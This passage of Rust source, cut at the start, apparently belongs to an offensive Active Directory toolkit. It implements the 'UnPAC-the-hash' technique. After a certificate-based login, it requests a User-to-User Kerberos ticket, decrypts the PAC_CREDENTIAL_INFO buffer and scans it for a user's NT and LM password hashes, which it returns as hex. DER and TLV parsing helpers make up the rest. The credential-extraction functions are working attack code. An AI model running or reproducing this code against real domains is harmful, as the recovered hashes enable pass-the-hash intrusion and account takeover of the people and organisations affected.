        return Err(format!("unexpected EncKDCRepPart tag 0x{:02x}", tag));
    };

    // key [0] EncryptionKey { keytype [0] INTEGER, keyvalue [1] OCTET STRING }
    let mut pos = 0;
    while pos < seq.len() {
        let (tag, val, consumed) = tlv_at(seq, pos)?;
        if tag == 0xa0 {
            // EncryptionKey
            let (_, key_seq) = tlv_parse(val)?;
            let mut etype = 0i32;
            let mut key_bytes = Vec::new();
            let mut kpos = 0;
            while kpos < key_seq.len() {
                let (ktag, kval, kc) = tlv_at(key_seq, kpos)?;
                if ktag == 0xa0 {
                    let (_, int_bytes) = tlv_parse(kval)?;
                    etype = parse_der_int(int_bytes);
                } else if ktag == 0xa1 {
                    let (_, oct) = tlv_parse(kval)?;
                    key_bytes = oct.to_vec();
                }
                kpos += kc;
            }
            return Ok((etype, key_bytes));
        }
        pos += consumed;
    }

    Err("No key in EncKDCRepPart".into())
}

// ── Key truncation (RFC 4556 §3.2.3.1) ───────────────────────────

fn truncate_key(value: &[u8], key_size: usize) -> Vec<u8> {
    let mut output = Vec::new();
    let mut current_num: u8 = 0;
    while output.len() < key_size {
        let mut hasher = Sha1::new();
        hasher.update(&[current_num]);
        hasher.update(value);
        let digest = hasher.finalize();
        let remaining = key_size - output.len();
        if remaining < digest.len() {
            output.extend_from_slice(&digest[..remaining]);
        } else {
            output.extend_from_slice(&digest);
        }
        current_num += 1;
    }
    output
}

// ── UnPAC-the-hash: extract NT hash from PAC ─────────────────────

/// U2U (User-to-User) TGS-REQ to get a ticket encrypted with our session key,
/// then extract PAC_CREDENTIAL_INFO (type 2) → NT hash.
pub async fn u2u_get_nt_hash(
    tgt: &client::Tgt,
    truncated_key: &[u8],
    username: &str,
    kdc: &str,
) -> Result<Vec<(String, String)>, String> {
    debug!("U2U TGS-REQ for {}@{}", username, tgt.crealm);

    let (dec_ticket, _dec_rep) = client::u2u_exchange(tgt, username, kdc).await?;

    // Parse EncTicketPart → authorization-data → PAC
    debug!(
        "decrypted ticket: {} bytes, first 16: {}",
        dec_ticket.len(),
        hex::encode(&dec_ticket[..dec_ticket.len().min(16)])
    );
    parse_pac_credentials(&dec_ticket, truncated_key)
}

fn parse_pac_credentials(enc_ticket_part: &[u8], pac_key: &[u8]) -> Result<Vec<(String, String)>, String> {
    // EncTicketPart: APPLICATION 3 { SEQUENCE { ... authorization-data [8] } }
    let (tag, content) = tlv_parse(enc_ticket_part)?;
    let inner = if tag == 0x63 {
        // APPLICATION 3
        let (_, seq) = tlv_parse(content)?;
        seq
    } else if tag == 0x30 {
        content
    } else {
        return Err(format!("unexpected EncTicketPart tag: 0x{:02x}", tag));
    };

    // Find authorization-data [10] = tag 0xaa
    // EncTicketPart fields: [0]flags [1]key [2]crealm [3]cname [4]transited
    //   [5]authtime [6]starttime [7]endtime [8]renew-till [9]caddr [10]authorization-data
    let mut pos = 0;
    let mut auth_data = &[][..];
    while pos < inner.len() {
        let (tag, val, consumed) = tlv_at(inner, pos)?;
        if tag == 0xaa {
            auth_data = val;
        }
        pos += consumed;
    }
    if auth_data.is_empty() {
        return Err("no authorization-data in ticket".into());
    }

    debug!(
        "auth_data: {} bytes, first8: {}",
        auth_data.len(),
        hex::encode(&auth_data[..auth_data.len().min(8)])
    );

    // AuthorizationData ::= SEQUENCE OF { ad-type [0] INTEGER, ad-data [1] OCTET STRING }
    let (_, ad_seq) = tlv_parse(auth_data)?;
    let mut pac_data: &[u8] = &[];
    let mut ad_pos = 0;
    while ad_pos < ad_seq.len() {
        let (_, ad_item, consumed) = tlv_at(ad_seq, ad_pos)?;
        // Parse ad-type
        let mut ipos = 0;
        let mut ad_type = 0i32;
        let mut ad_value: &[u8] = &[];
        while ipos < ad_item.len() {
            let (tag, val, ic) = tlv_at(ad_item, ipos)?;
            match tag {
                0xa0 => {
                    let (_, tval) = tlv_parse(val)?;
                    ad_type = parse_int_signed(tval);
                }
                0xa1 => {
                    let (_, oval) = tlv_parse(val)?;
                    ad_value = oval;
                }
                _ => {}
            }
            ipos += ic;
        }
        if ad_type == 1 {
            // AD-IF-RELEVANT — recurse
            let (_, irel_seq) = tlv_parse(ad_value)?;
            let mut rpos = 0;
            while rpos < irel_seq.len() {
                let (_, ritem, rc) = tlv_at(irel_seq, rpos)?;
                let mut rtype = 0i32;
                let mut rval: &[u8] = &[];
                let mut ripos = 0;
                while ripos < ritem.len() {
                    let (tag, val, ric) = tlv_at(ritem, ripos)?;
                    match tag {
                        0xa0 => {
                            let (_, tv) = tlv_parse(val)?;
                            rtype = parse_int_signed(tv);
                        }
                        0xa1 => {
                            let (_, ov) = tlv_parse(val)?;
                            rval = ov;
                        }
                        _ => {}
                    }
                    ripos += ric;
                }
                if rtype == 128 {
                    // AD-WIN2K-PAC
                    pac_data = rval;
                }
                rpos += rc;
            }
        }
        ad_pos += consumed;
    }

    if pac_data.is_empty() {
        return Err("no PAC found in ticket authorization-data".into());
    }

    debug!("PAC data: {} bytes", pac_data.len());
    extract_pac_credential_info(pac_data, pac_key)
}

fn extract_pac_credential_info(pac_data: &[u8], pac_key: &[u8]) -> Result<Vec<(String, String)>, String> {
    // PACTYPE: cBuffers(u32 LE), Version(u32 LE), Buffers(array of PAC_INFO_BUFFER)
    if pac_data.len() < 8 {
        return Err("PAC too short".into());
    }
    let cbuffers = u32::from_le_bytes(pac_data[0..4].try_into().unwrap()) as usize;
    let _version = u32::from_le_bytes(pac_data[4..8].try_into().unwrap());
    debug!("PAC: {} buffers", cbuffers);

    let mut creds = Vec::new();
    let mut offset = 8;
    for _ in 0..cbuffers {
        if offset + 16 > pac_data.len() {
            break;
        }
        let ul_type = u32::from_le_bytes(pac_data[offset..offset + 4].try_into().unwrap());
        let cb_size = u32::from_le_bytes(pac_data[offset + 4..offset + 8].try_into().unwrap()) as usize;
        let buf_offset = u64::from_le_bytes(pac_data[offset + 8..offset + 16].try_into().unwrap()) as usize;
        offset += 16;

        debug!("PAC buffer: type={}, size={}, offset={}", ul_type, cb_size, buf_offset);

        if ul_type == 2 && buf_offset + cb_size <= pac_data.len() {
            // PAC_CREDENTIAL_INFO
            let cred_buf = &pac_data[buf_offset..buf_offset + cb_size];
            if cred_buf.len() < 12 {
                continue;
            }
            let _cred_version = u32::from_le_bytes(cred_buf[0..4].try_into().unwrap());
            let enc_type = u32::from_le_bytes(cred_buf[4..8].try_into().unwrap()) as i32;
            let serialized = &cred_buf[8..];

            debug!("PAC_CREDENTIAL_INFO: enctype={}, data={} bytes", enc_type, serialized.len());

            let key = crypto::Key::new(enc_type, pac_key.to_vec());
            let decrypted = crypto::krb_decrypt(&key, 16, serialized)
                .map_err(|e| format!("decrypt PAC credentials: {}", e))?;

            debug!("Decrypted PAC credential data: {} bytes", decrypted.len());

            // Skip TypeSerialization1 header (28 bytes: Version(1B) + Endianness(1B) +
            // CommonHeaderLength(2B) + Filler(4B) + ObjectBufferLength(4B) +
            // Filler(8B) + ReferentID(4B) + padding(4B))
            // The header is variable but typically 20 bytes + 4 byte referent + 4 padding = 28
            // Find the CredentialCount after the header
            if decrypted.len() < 28 {
                continue;
            }

            // TypeSerialization1: 20 bytes, then 4 byte ReferentID, then data
            let ts_end = 24;
            if ts_end + 4 > decrypted.len() {
                continue;
            }
            let cred_count = u32::from_le_bytes(
                decrypted[ts_end..ts_end + 4].try_into().unwrap(),
            ) as usize;
            debug!("PAC_CREDENTIAL_DATA: {} credentials", cred_count);

            let mut data_pos = ts_end + 4;
            for _ in 0..cred_count {
                // SECPKG_SUPPLEMENTAL_CRED:
                // PackageName: RPC_UNICODE_STRING (MaxLength(2B) + Length(2B) + ReferentPtr(4B))
                // CredentialSize: u32
                // Credentials: conformant array ptr (4B)
                if data_pos + 12 > decrypted.len() {
                    break;
                }
                let _pkg_max_len = u16::from_le_bytes(decrypted[data_pos..data_pos + 2].try_into().unwrap());
                let pkg_len = u16::from_le_bytes(decrypted[data_pos + 2..data_pos + 4].try_into().unwrap()) as usize;
                let _pkg_ptr = u32::from_le_bytes(decrypted[data_pos + 4..data_pos + 8].try_into().unwrap());
                let cred_size = u32::from_le_bytes(decrypted[data_pos + 8..data_pos + 12].try_into().unwrap()) as usize;
                let _cred_ptr = u32::from_le_bytes(decrypted[data_pos + 12..data_pos + 16].try_into().unwrap());
                data_pos += 16;

                // Skip conformant array headers + package name string
                // Package name characters follow after all the struct referents
                // For NTLM, the structure after all headers is:
                //   NTLM_SUPPLEMENTAL_CREDENTIAL { Version(4B), Flags(4B), LmPassword(16B), NtPassword(16B) }
                // We'll scan for the NTLM cred by looking for the right sized block
                let _ = (pkg_len, cred_size);
            }

            // Simpler approach: just scan the decrypted blob for the NTLM credential.
            // The NTLM_SUPPLEMENTAL_CREDENTIAL is 40 bytes: Version(4) + Flags(4) + LmPwd(16) + NtPwd(16)
            // The package name "NTLM" (UTF-16LE) = 4e 00 54 00 4c 00 4d 00
            let ntlm_marker = b"N\x00T\x00L\x00M\x00";
            if let Some(marker_pos) = decrypted.windows(ntlm_marker.len())
                .position(|w| w == ntlm_marker)
            {
                // After the marker and some NDR overhead, find the 40-byte NTLM struct
                // Scan from marker_pos forward for the NTLM_SUPPLEMENTAL_CREDENTIAL
                // It has Version=0, Flags=0|2, then LM(16) + NT(16)
                let search_start = marker_pos + ntlm_marker.len();
                for scan in search_start..decrypted.len().saturating_sub(40) {
                    let ver = u32::from_le_bytes(decrypted[scan..scan + 4].try_into().unwrap());
                    let flags = u32::from_le_bytes(decrypted[scan + 4..scan + 8].try_into().unwrap());
                    if ver == 0 && (flags == 0 || flags == 2) {
                        let lm = &decrypted[scan + 8..scan + 24];
                        let nt = &decrypted[scan + 24..scan + 40];
                        if nt != [0u8; 16] {
                            creds.push(("NT".to_string(), hex::encode(nt)));
                        }
                        if lm != [0u8; 16] {
                            creds.push(("LM".to_string(), hex::encode(lm)));
                        }
                        break;
                    }
                }
            }
        }
    }

    Ok(creds)
}

fn parse_int_signed(data: &[u8]) -> i32 {
    match data.len() {
        0 => 0,
        1 => data[0] as i8 as i32,
        2 => i16::from_be_bytes(data[..2].try_into().unwrap()) as i32,
        3 => {
            let mut buf = [0u8; 4];
            if data[0] & 0x80 != 0 { buf[0] = 0xff; }
            buf[1..4].copy_from_slice(data);
            i32::from_be_bytes(buf)
        }
        _ => i32::from_be_bytes(data[data.len() - 4..].try_into().unwrap()),
    }
}

fn parse_krb_error_raw(data: &[u8]) -> String {
    // Quick extraction of error-code and e-text from KRB-ERROR
    if let Ok((_, outer)) = tlv_parse(data) {
        if let Ok((_, inner)) = tlv_parse(outer) {
            let mut pos = 0;
            let mut ecode = 0;
            let mut etext = String::new();
            while pos < inner.len() {
                if let Ok((tag, val, consumed)) = tlv_at(inner, pos) {
                    match tag {
                        0xa6 => {
                            if let Ok((_, v)) = tlv_parse(val) {
                                ecode = parse_int_signed(v);
                            }
                        }
                        0xa8 => {
                            if let Ok((_, v)) = tlv_parse(val) {
                                etext = String::from_utf8_lossy(v).to_string();
                            }
                        }
                        _ => {}
                    }
                    pos += consumed;
                } else {
                    break;
                }
            }
            return format!("error-code={} {}", ecode, etext);
        }
    }
    format!("unparseable KRB-ERROR ({} bytes)", data.len())
}

fn tgt_ticket_der(tgt: &client::Tgt) -> Result<Vec<u8>, String> {
    picky_asn1_der::to_vec(&tgt.ticket).map_err(|e| format!("encode ticket: {}", e))
}

fn encrypted_data_der(etype: i32, cipher: &[u8]) -> Vec<u8> {
    der_seq_v(&[
        der_ctx(0, &der_int(&(etype as u32).to_be_bytes())),
        der_ctx(2, &der_octet(cipher)),
    ])
}

fn build_principal_name(name_type: u8, parts: &[&str]) -> Vec<u8> {
    let components: Vec<Vec<u8>> = parts.iter().map(|p| der_general_string(p)).collect();
    der_seq_v(&[
        der_ctx(0, &der_int(&[name_type])),
        der_ctx(1, &der_seq_v(&components)),
    ])
}

fn der_general_string(s: &str) -> Vec<u8> {
    der_tag(0x1b, s.as_bytes())
}

fn der_bit_string(bytes: &[u8]) -> Vec<u8> {
    let mut content = vec![0u8]; // unused bits = 0
    content.extend_from_slice(bytes);
    der_tag(0x03, &content)
}

fn der_bit_string_with_unused(unused: u8, bytes: &[u8]) -> Vec<u8> {
    let mut content = vec![unused];
    content.extend_from_slice(bytes);
    der_tag(0x03, &content)
}

fn generalized_time_from_epoch(secs: u64) -> String {
    let dt = chrono::DateTime::from_timestamp(secs as i64, 0).unwrap();
    dt.format("%Y%m%d%H%M%SZ").to_string()
}

fn der_generalized_time(s: &str) -> Vec<u8> {
    der_tag(0x18, s.as_bytes())
}

// ── TLV parsing helpers ───────────────────────────────────────────

fn tlv_parse(data: &[u8]) -> Result<(u8, &[u8]), String> {
    if data.len() < 2 {
        return Err("TLV too short".into());
    }
    let tag = data[0];
    let (len, hdr) = if data[1] & 0x80 == 0 {
        (data[1] as usize, 2)
    } else {
        let n = (data[1] & 0x7f) as usize;
        if data.len() < 2 + n {
            return Err("TLV length truncated".into());
        }
        let mut l = 0usize;
        for i in 0..n {
            l = (l << 8) | data[2 + i] as usize;
        }
        (l, 2 + n)
    };
    if data.len() < hdr + len {
        return Err(format!("TLV content truncated: need {} have {}", hdr + len, data.len()));
    }
    Ok((tag, &data[hdr..hdr + len]))
}

fn tlv_at(data: &[u8], pos: usize) -> Result<(u8, &[u8], usize), String> {
    if pos >= data.len() {
        return Err("past end".into());
    }
    let slice = &data[pos..];
    let (tag, val) = tlv_parse(slice)?;
    let consumed = slice.len() - (slice.len() - (val.as_ptr() as usize - slice.as_ptr() as usize) - val.len());
    // Simpler: hdr + len
    let hdr = val.as_ptr() as usize - slice.as_ptr() as usize;
    Ok((tag, val, hdr + val.len()))
}

fn parse_der_int(data: &[u8]) -> i32 {
    let mut val = 0i32;
    for &b in data {
        val = (val << 8) | b as i32;
    }
    val
}

fn find_context_int(seq: &[u8], tag_num: u8) -> i32 {
    let target = 0xa0 | tag_num;
    let mut pos = 0;
    while pos < seq.len() {
        if let Ok((tag, val, consumed)) = tlv_at(seq, pos) {
            if tag == target {
                if let Ok((_, int_bytes)) = tlv_parse(val) {
                    return parse_der_int(int_bytes);
                }
            }
            pos += consumed;
        } else {
            break;
        }
    }
    0
}
